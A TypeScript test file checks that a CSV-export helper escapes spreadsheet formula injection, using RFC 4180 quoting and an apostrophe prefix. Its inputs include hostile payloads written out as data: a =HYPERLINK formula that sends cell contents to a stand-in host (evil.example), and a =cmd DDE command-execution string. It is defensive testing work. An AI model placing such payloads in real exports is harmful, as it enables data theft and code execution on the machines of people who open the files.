import { describe, expect, it } from 'vitest';

import { csvCell, csvDocument, csvRow } from '../../src/common/csv.js';

/**
 * CSV formula injection — the hole flagged in the security review.
 *
 * A CSV is not a data format once a human opens it; it is a program. Excel,
 * LibreOffice and Sheets all evaluate a cell starting with `=`, `+`, `-`, `@` or a
 * leading tab/CR. So a display name — which comes from Active Directory, which
 * employees can sometimes set — becomes code running on the finance laptop that
 * exports the redemption queue.
 *
 * These tests are written as attacks rather than as unit cases, because the thing
 * being defended is a specific, well-known exploit and the tests should say so.
 */

/**
 * What the SPREADSHEET will see in the cell, after CSV parsing.
 *
 * Asserting on the raw output would be wrong: a payload containing a comma gets
 * wrapped in quotes, so the escaped cell starts with `"` and the apostrophe sits
 * inside — which is exactly right, and would fail a naive `startsWith("'")`. The
 * defence lives in the PARSED value, so that is what these tests check.
 */
function parsed(cell: string): string {
  if (!cell.startsWith('"')) return cell;
  return cell.slice(1, -1).replaceAll('""', '"');
}

describe('a cell cannot become a formula', () => {
  it('NEUTRALISES =HYPERLINK, the credential-exfiltration payload', () => {
    const attack = '=HYPERLINK("https://evil.example/?"&A1&A2,"Click for your bonus")';
    // Prefixed with an apostrophe, which every major spreadsheet reads as "text"
    // and strips on display.
    expect(parsed(csvCell(attack)).startsWith("'=")).toBe(true);
    // And the payload survives intact as text — escaping must not corrupt data.
    expect(parsed(csvCell(attack))).toBe(`'${attack}`);
  });

  it('neutralises the =cmd|... command-execution form', () => {
    expect(csvCell(`=cmd|'/c calc'!A1`).startsWith("'")).toBe(true);
  });

  it('covers every leading character a spreadsheet treats as a formula', () => {
    for (const lead of ['=', '+', '-', '@', '\t', '\r']) {
      const cell = csvCell(`${lead}SUM(A1:A9)`);
      expect(parsed(cell).startsWith("'"), `lead ${JSON.stringify(lead)}`).toBe(true);
    }
  });

  it('QUOTING ALONE WOULD NOT BE ENOUGH — the apostrophe is the fix', () => {
    // `"=1+1"` still evaluates in Excel. This is the reason this module exists
    // instead of a join(',') at the call site.
    const cell = csvCell('=1+1');
    expect(cell).toContain("'");
    expect(cell).not.toBe('"=1+1"');
  });

  it('leaves an ordinary name alone', () => {
    expect(csvCell('Amirhossein Haddadi')).toBe('Amirhossein Haddadi');
  });

  it('leaves a Persian name alone and unescaped', () => {
    expect(csvCell('امین علیزاده')).toBe('امین علیزاده');
  });

  it('does not mangle a negative number into text', () => {
    // A ledger delta of -25 is a value, not an attack. Escaping it would make every
    // export of the ledger unreadable as numbers.
    expect(csvCell(-25)).toBe('-25');
    // But a STRING starting with a hyphen is still suspect — that is the attack form.
    expect(csvCell('-25+SUM(A1)')).toBe("'-25+SUM(A1)");
  });
});

describe('RFC 4180 escaping', () => {
  it('quotes and doubles an embedded quote', () => {
    expect(csvCell('She said "no"')).toBe('"She said ""no"""');
  });

  it('quotes a value containing the delimiter', () => {
    expect(csvCell('Haddadi, Amirhossein')).toBe('"Haddadi, Amirhossein"');
  });

  it('quotes a value containing a newline, so it cannot forge a row', () => {
    // Without this, a decision note containing a newline injects an extra record —
    // which is how an export gains rows nobody wrote.
    expect(csvCell('line one\nline two')).toBe('"line one\nline two"');
  });

  it('renders null and undefined as empty rather than the word "null"', () => {
    expect(csvCell(null)).toBe('');
    expect(csvCell(undefined)).toBe('');
  });

  it('renders a Date as ISO-8601, which sorts and parses everywhere', () => {
    expect(csvCell(new Date('2026-08-08T09:00:00.000Z'))).toBe('2026-08-08T09:00:00.000Z');
  });
});

describe('the document', () => {
  it('starts with a UTF-8 BOM so Excel does not mojibake Persian names', () => {
    const doc = csvDocument(['name'], [['امین']]);
    expect(doc.charCodeAt(0)).toBe(0xfeff);
  });

  it('uses CRLF line endings', () => {
    const doc = csvDocument(['a', 'b'], [[1, 2]]);
    expect(doc).toContain('\r\n');
    expect(doc.endsWith('\r\n')).toBe(true);
  });

  it('puts the header first and one row per record', () => {
    const doc = csvDocument(['id', 'cost'], [['abc', 100], ['def', 200]]);
    const lines = doc.replace('﻿', '').trimEnd().split('\r\n');
    expect(lines).toEqual(['id,cost', 'abc,100', 'def,200']);
  });

  it('survives a hostile row end to end', () => {
    const doc = csvDocument(
      ['person', 'note'],
      [['=1+1', 'wants it in "large", not medium\nurgent']],
    );
    const body = doc.replace('﻿', '');
    expect(body).toContain("'=1+1");
    expect(body).toContain('"wants it in ""large"", not medium\nurgent"');
  });
});

describe('csvRow', () => {
  it('joins cells with commas after escaping each one', () => {
    expect(csvRow(['a', '=b', 'c,d'])).toBe(`a,'=b,"c,d"`);
  });
});
